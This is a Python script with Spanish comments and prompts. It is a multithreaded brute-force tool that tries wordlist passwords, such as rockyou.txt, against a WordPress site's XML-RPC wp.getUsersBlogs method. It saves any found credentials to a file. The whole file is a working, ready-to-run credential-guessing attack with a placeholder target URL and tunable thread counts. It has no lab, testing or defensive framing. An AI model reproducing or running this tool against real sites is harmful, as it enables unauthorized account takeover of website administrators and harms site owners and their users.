import xmlrpc.client
import concurrent.futures
import sys
import time
import threading
from queue import Queue
import os
import socket

class WordPressBruteForcer:
    def __init__(self, target_url, wordlist_path, username, max_workers=100, timeout=10):
        self.target_url = target_url
        self.wordlist_path = wordlist_path
        self.username = username
        self.max_workers = max_workers
        self.timeout = timeout
        self.found = False
        self.lock = threading.Lock()
        self.attempts = 0
        self.start_time = time.time()
        self.password_queue = Queue(maxsize=10000)
        self.producer_finished = False
        
    def create_server_proxy(self):
        """Crea un ServerProxy con timeout configurado"""
        # Configurar timeout a nivel de socket
        import http.client
        original_HTTPConnection = http.client.HTTPConnection
        
        class TimeoutHTTPConnection(http.client.HTTPConnection):
            def connect(self):
                http.client.HTTPConnection.connect(self)
                self.sock.settimeout(self.timeout)
        
        # Aplicar el timeout
        http.client.HTTPConnection = TimeoutHTTPConnection
        http.client.HTTPConnection.timeout = self.timeout
        
        # Crear el proxy
        server = xmlrpc.client.ServerProxy(self.target_url)
        
        # Restaurar conexión original
        http.client.HTTPConnection = original_HTTPConnection
        
        return server
    
    def password_producer(self):
        """Lee la wordlist y pone contraseñas en la cola"""
        try:
            line_count = 0
            with open(self.wordlist_path, 'r', encoding='latin-1', errors='ignore') as f:
                for line in f:
                    if self.found:
                        break
                    password = line.strip()
                    if password:
                        self.password_queue.put(password, block=True, timeout=5)
                        line_count += 1
                        
                        # Mostrar progreso cada 100,000 líneas
                        if line_count % 100000 == 0:
                            elapsed = time.time() - self.start_time
                            with self.lock:
                                print(f"\r[+] Leídas: {line_count:,} | "
                                      f"Intentos: {self.attempts:,} | "
                                      f"Cola: {self.password_queue.qsize()}", end="")
        except Exception as e:
            print(f"\n[!] Error en productor: {e}")
        finally:
            self.producer_finished = True
            print(f"\n[+] Productor terminado. Total líneas leídas: {line_count:,}")
    
    def try_password_worker(self):
        """Worker que toma contraseñas de la cola y las prueba"""
        while not self.found:
            try:
                # Obtener contraseña de la cola
                password = self.password_queue.get(timeout=2)
                
                try:
                    # Crear nueva conexión para cada intento
                    server = xmlrpc.client.ServerProxy(self.target_url)
                    
                    # Llamar al método con timeout
                    import socket
                    socket.setdefaulttimeout(self.timeout)
                    
                    result = server.wp.getUsersBlogs(self.username, password)
                    
                    with self.lock:
                        self.found = True
                        return password
                        
                except xmlrpc.client.Fault as e:
                    # Error de autenticación
                    pass
                except Exception as e:
                    # Otros errores (timeout, conexión, etc.)
                    pass
                finally:
                    with self.lock:
                        self.attempts += 1
                        # Mostrar progreso cada 100 intentos
                        if self.attempts % 100 == 0:
                            elapsed = time.time() - self.start_time
                            speed = self.attempts / max(elapsed, 1)
                            print(f"\r[+] Intentos: {self.attempts:,} | "
                                  f"Velocidad: {speed:.1f} pps | "
                                  f"Cola: {self.password_queue.qsize():,}", end="")
                
                self.password_queue.task_done()
                
            except Exception as e:
                # Cola vacía o timeout
                if self.producer_finished and self.password_queue.empty():
                    break
                continue
        
        return None
    
    def run(self):
        """Ejecuta el ataque con productor-consumidor"""
        print(f"[+] Target: {self.target_url}")
        print(f"[+] Username: {self.username}")
        print(f"[+] Wordlist: {self.wordlist_path}")
        print(f"[+] Workers: {self.max_workers}")
        print(f"[+] Timeout: {self.timeout} segundos")
        print("[+] Iniciando ataque...\n")
        
        # Mostrar tamaño de wordlist
        try:
            file_size = os.path.getsize(self.wordlist_path)
            print(f"[+] Tamaño wordlist: {file_size / (1024*1024):.1f} MB")
        except:
            pass
        
        # Iniciar productor
        producer_thread = threading.Thread(target=self.password_producer, daemon=True)
        producer_thread.start()
        
        # Esperar a que la cola tenga algo
        print("[+] Esperando que se carguen contraseñas...")
        time.sleep(3)
        
        if self.password_queue.empty():
            print("[!] No se están cargando contraseñas")
            # Forzar salida del productor
            self.producer_finished = True
            return None
        
        print(f"[+] Cola inicial: {self.password_queue.qsize()} contraseñas")
        print("[+] Iniciando workers...\n")
        
        # Crear workers
        found_password = None
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            # Iniciar workers
            worker_futures = [executor.submit(self.try_password_worker) 
                             for _ in range(self.max_workers)]
            
            # Esperar resultados
            for future in concurrent.futures.as_completed(worker_futures):
                result = future.result()
                if result:
                    found_password = result
                    self.found = True
                    # Cancelar otros workers
                    for f in worker_futures:
                        f.cancel()
                    executor.shutdown(wait=False)
                    break
        
        # Resultados finales
        elapsed = time.time() - self.start_time
        print(f"\n\n{'='*60}")
        
        if found_password:
            print(f"[+] CONTRASEÑA ENCONTRADA!")
            print(f"[+] Usuario: {self.username}")
            print(f"[+] Password: {found_password}")
            print(f"[+] Tiempo total: {elapsed:.2f} segundos")
            print(f"[+] Intentos: {self.attempts:,}")
            print(f"[+] Velocidad: {self.attempts/max(elapsed, 1):.2f} pps")
            
            # Guardar resultado
            try:
                with open("password_found.txt", "w") as f:
                    f.write(f"URL: {self.target_url}\n")
                    f.write(f"Usuario: {self.username}\n")
                    f.write(f"Password: {found_password}\n")
                    f.write(f"Tiempo: {elapsed:.2f}s\n")
                    f.write(f"Intentos: {self.attempts}\n")
                print("[+] Resultado guardado en password_found.txt")
            except:
                pass
        else:
            print("[-] Contraseña NO encontrada")
            print(f"[+] Intentos realizados: {self.attempts:,}")
            print(f"[+] Tiempo total: {elapsed:.2f} segundos")
            print(f"[+] Velocidad promedio: {self.attempts/max(elapsed, 1):.2f} pps")
        
        print(f"{'='*60}")
        return found_password

# Versión SIMPLE y RÁPIDA
def brute_force_simple(target_url, username, wordlist_path, max_workers=200):
    """Versión simple sin colas complejas"""
    print("[+] MODO SIMPLE Y RÁPIDO")
    print(f"[+] Workers: {max_workers}")
    
    found_password = None
    attempts = 0
    start_time = time.time()
    lock = threading.Lock()
    
    def try_password(password):
        nonlocal found_password, attempts
        
        if found_password:
            return False
            
        try:
            # Configurar timeout global
            import socket
            socket.setdefaulttimeout(5)
            
            server = xmlrpc.client.ServerProxy(target_url)
            result = server.wp.getUsersBlogs(username, password)
            
            with lock:
                found_password = password
            return True
            
        except xmlrpc.client.Fault:
            # Error de autenticación normal
            pass
        except Exception as e:
            # Otros errores
            pass
        
        with lock:
            attempts += 1
            if attempts % 500 == 0:
                elapsed = time.time() - start_time
                print(f"\r[+] Procesados: {attempts:,} | "
                      f"Velocidad: {attempts/max(elapsed, 1):.0f} pps", end="")
        
        return False
    
    # Leer passwords y procesar
    passwords = []
    try:
        # Leer chunk de passwords
        with open(wordlist_path, 'r', encoding='latin-1', errors='ignore') as f:
            for line in f:
                password = line.strip()
                if password:
                    passwords.append(password)
                    if len(passwords) >= 10000:  # Procesar en chunks de 10k
                        break
        
        print(f"[+] Procesando chunk de {len(passwords):,} contraseñas...")
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            # Enviar todas las contraseñas del chunk
            future_to_pass = {executor.submit(try_password, pwd): pwd for pwd in passwords}
            
            for future in concurrent.futures.as_completed(future_to_pass):
                if future.result():  # Si devuelve True, encontró la contraseña
                    executor.shutdown(wait=False, cancel_futures=True)
                    break
                    
    except Exception as e:
        print(f"\n[!] Error: {e}")
    
    return found_password

if __name__ == "__main__":
    # CONFIGURACIÓN - ¡CAMBIAR ESTO!
    TARGET_URL = "http://tusitio.com/xmlrpc.php"  # ← URL OBJETIVO
    USERNAME = "admin"  # ← USUARIO A PROBAR
    WORDLIST = "/usr/share/wordlists/rockyou.txt"
    
    # AJUSTES DE RENDIMIENTO (ajustar según tu hardware)
    MAX_WORKERS = 150     # Número de hilos simultáneos
    TIMEOUT = 5           # Timeout por conexión (segundos)
    
    print("="*60)
    print("WORDPRESS XML-RPC BRUTE FORCER - VERSIÓN CORREGIDA")
    print("="*60)
    
    # Verificar wordlist
    if not os.path.exists(WORDLIST):
        print(f"[!] Error: No se encuentra {WORDLIST}")
        print("[+] Intentando descomprimir rockyou.txt.gz...")
        try:
            os.system("sudo gunzip /usr/share/wordlists/rockyou.txt.gz 2>/dev/null")
            if os.path.exists(WORDLIST):
                print("[+] Wordlist descomprimida exitosamente")
            else:
                print("[!] Descarga rockyou.txt o especifica otra wordlist")
                sys.exit(1)
        except:
            print("[!] Especifica una wordlist válida con: python3 script.py /ruta/a/wordlist.txt")
            sys.exit(1)
    
    # Verificar conexión al target
    print(f"[+] Probando conexión a {TARGET_URL}...")
    try:
        server = xmlrpc.client.ServerProxy(TARGET_URL)
        # Configurar timeout
        import socket
        socket.setdefaulttimeout(10)
        
        # Probar método system.listMethods
        methods = server.system.listMethods()
        if 'wp.getUsersBlogs' in methods:
            print("[+] ✓ XML-RPC funcionando y método disponible")
        else:
            print("[!] Método wp.getUsersBlogs no disponible")
            print(f"[+] Métodos disponibles: {methods}")
            sys.exit(1)
            
    except Exception as e:
        print(f"[!] Error conectando a {TARGET_URL}")
        print(f"[!] Detalles: {e}")
        print("\n[+] Verifica:")
        print("    1. La URL es correcta (debe terminar en /xmlrpc.php)")
        print("    2. El sitio tiene XML-RPC habilitado")
        print("    3. No hay firewall bloqueando la conexión")
        sys.exit(1)
    
    # Elegir modo
    print("\n[1] Modo Productor-Consumidor (recomendado para wordlists grandes)")
    print("[2] Modo Simple (más rápido para pruebas iniciales)")
    
    try:
        choice = input("\nSelecciona modo (1/2): ").strip()
    except KeyboardInterrupt:
        print("\n[!] Interrumpido por usuario")
        sys.exit(0)
    
    if choice == "2":
        print("\n[+] Iniciando modo simple...")
        password = brute_force_simple(
            TARGET_URL, 
            USERNAME, 
            WORDLIST,
            max_workers=MAX_WORKERS
        )
    else:
        print("\n[+] Iniciando modo productor-consumidor...")
        brforcer = WordPressBruteForcer(
            target_url=TARGET_URL,
            wordlist_path=WORDLIST,
            username=USERNAME,
            max_workers=MAX_WORKERS,
            timeout=TIMEOUT
        )
        password = brforcer.run()
    
    # Resultado final
    if password:
        print(f"\n{'#'*60}")
        print(f"# PASSWORD ENCONTRADA: {password}")
        print(f"{'#'*60}")
        print(f"\n[+] Credenciales: {USERNAME}:{password}")
        print(f"[+] URL: {TARGET_URL}")
    else:
        print("\n[-] El ataque no encontró la contraseña")
        print("[+] Considera:")
        print("    - Probar con otro usuario")
        print("    - Usar una wordlist diferente")
        print("    - Verificar que XML-RPC esté realmente habilitado")
